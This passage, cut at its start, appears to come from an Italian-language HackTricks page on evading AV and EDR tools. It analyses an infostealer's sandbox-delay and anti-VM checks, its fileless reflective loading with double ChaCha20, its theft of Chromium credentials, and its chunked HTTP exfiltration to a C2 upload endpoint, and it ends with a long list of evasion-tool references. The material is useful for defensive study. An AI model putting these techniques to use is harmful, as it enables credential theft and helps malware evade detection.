Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Logica stratificata di `check_antivm`

- La variante A scorre l'elenco dei processi, calcola un checksum progressivo personalizzato per ciascun nome e lo confronta con elenchi di blocco incorporati relativi a debugger e sandbox; ripete il calcolo del checksum sul nome del computer e controlla directory di lavoro come `C:\analysis`.
- La variante B esamina le proprietà del sistema (numero minimo di processi, tempo di attività recente), chiama `OpenServiceA("VBoxGuest")` per rilevare le aggiunte di VirtualBox ed esegue controlli temporali attorno alle sospensioni per individuare l'esecuzione passo-passo. Qualsiasi rilevamento interrompe l'esecuzione prima dell'avvio dei moduli.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Helper fileless e caricamento riflessivo con doppia ChaCha20

- La DLL/EXE principale incorpora un helper per le credenziali di Chromium, che viene scritto su disco oppure mappato manualmente in memoria; in modalità fileless, l'helper risolve autonomamente importazioni e rilocazioni, evitando di scrivere artefatti su disco.
- L'helper memorizza una DLL di secondo stadio, cifrata due volte con ChaCha20 (due chiavi da 32 byte e nonce da 12 byte). Dopo entrambi i passaggi, carica il blob in modo riflessivo (senza `LoadLibrary`) e chiama le esportazioni `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` derivate da [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Le routine di ChromElevator usano l'hollowing riflessivo dei processi tramite syscall dirette per iniettare codice in un browser Chromium attivo, ereditare le chiavi di AppBound Encryption e decifrare password, cookie e carte di credito direttamente dai database SQLite, nonostante le protezioni ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Raccolta modulare in memoria ed esfiltrazione HTTP a blocchi

- `create_memory_based_log` scorre una tabella globale di puntatori a funzione `memory_generators` e avvia un thread per ogni modulo abilitato (Telegram, Discord, Steam, screenshot, documenti, estensioni del browser e così via). Ogni thread scrive i risultati in buffer condivisi e comunica il numero di file dopo una finestra di attesa di circa 45 s.
- Al termine, tutto viene compresso con la libreria `miniz` collegata staticamente e salvato come `%TEMP%\\Log.zip`. `ThreadPayload1` attende quindi 15 s e invia l’archivio in streaming, in blocchi da 10 MB, tramite HTTP POST a `http://<C2>:6767/upload`, simulando un browser con un delimitatore `multipart/form-data` (`----WebKitFormBoundary***`). Ogni blocco aggiunge `User-Agent: upload`, `auth: <build_id>`, `w: <campaign_tag>` facoltativo e, nell’ultimo blocco, `complete: true` per segnalare al C2 che il riassemblaggio è terminato.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Tecniche avanzate di evasione: precisione nello stomping dei moduli](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [iniezione di processi Windows di toneillcodes](https://github.com/toneillcodes/windows-process-injection)
- [3] [Blog di Crystal Kit](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Stack di chiamate: niente più lasciapassare per il malware](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – documentazione](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – esempio](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – esempio](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – spoofing dello stack di chiamate PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Nuova catena d’infezione e offuscamento basato su ConfuserEx per il malware DarkCloud Stealer](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Ci si dovrebbe fidare del proprio zero trust? Elusione dei controlli di postura di Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Prima di ToolShell: analisi delle precedenti operazioni ransomware di Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: abuso delle esportazioni inoltrate](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Inventario delle esportazioni inoltrate di Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Ordine di ricerca delle librerie a collegamento dinamico](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Sicurezza dei processi e diritti di accesso](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – Riferimento EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Monitoraggio dei processi](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Launcher CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – Contrastare gli EDR con il supporto di Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Abbattere la barriera protettiva di Windows Defender con la tecnica di reindirizzamento delle cartelle](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – riferimento ai comandi mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Dietro il puro sipario: da RAT a builder a coder](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer sta arrivando in città: un nuovo e ambizioso infostealer](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Decrittografia della crittografia App-Bound di Chrome](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: sconfiggere il malware Node.js con il tracciamento delle API](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [La bella addormentata: mettere a dormire Adaptix con Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Avvelenamento dei parametri di processo](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Cyberdefense – caricatore p3](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [La bella addormentata II: CFG, CET e contraffazione dello stack](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Offuscamento del sonno di Ekko](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Nascondere l'ETW di Dotnet](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Abusare di Chrome Remote Desktop nelle operazioni di Red Team: una guida pratica](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: trasformare il driver di ripristino di Defender in una primitiva operativa del kernel](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Esporta-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Codice di accompagnamento di Function Peekaboo di MDSec](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: creare funzioni auto-mascheranti con LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn - funzione VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - codice sorgente di InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - funzione CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Creare un processo figlio con input e output reindirizzati](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: ricreare strumenti C# con WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - Compilazione di progetti C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Proof of concept e codice sorgente di DLLParty](https://github.com/epersic/DLLParty)
- [47] [DLLParty — Abuso degli interni del pool di thread per l'iniezione di DLL senza shellcode](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [Dataset di benchmark EMBER2024 e strumenti thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Utilizzo di EMBER2024 per valutare gli impianti del red team](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Elusione dei rilevamenti basati sull'apprendimento automatico](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – Framework di caricamento .NET basato su XAML NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – Enumerazione AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – Metodo IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - Analisi tecnica di 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Panoramica di tprtdll-Injection e inventario delle esportazioni](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [PoC di auto-iniezione Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [PoC di iniezione cross-process Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Articolo di ricerca sullo ScriptBlock Smuggling](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [PoC di BC-SECURITY sullo ScriptBlock Smuggling di PowerShell](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [Analisi di iPurple sullo ScriptBlock Smuggling](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
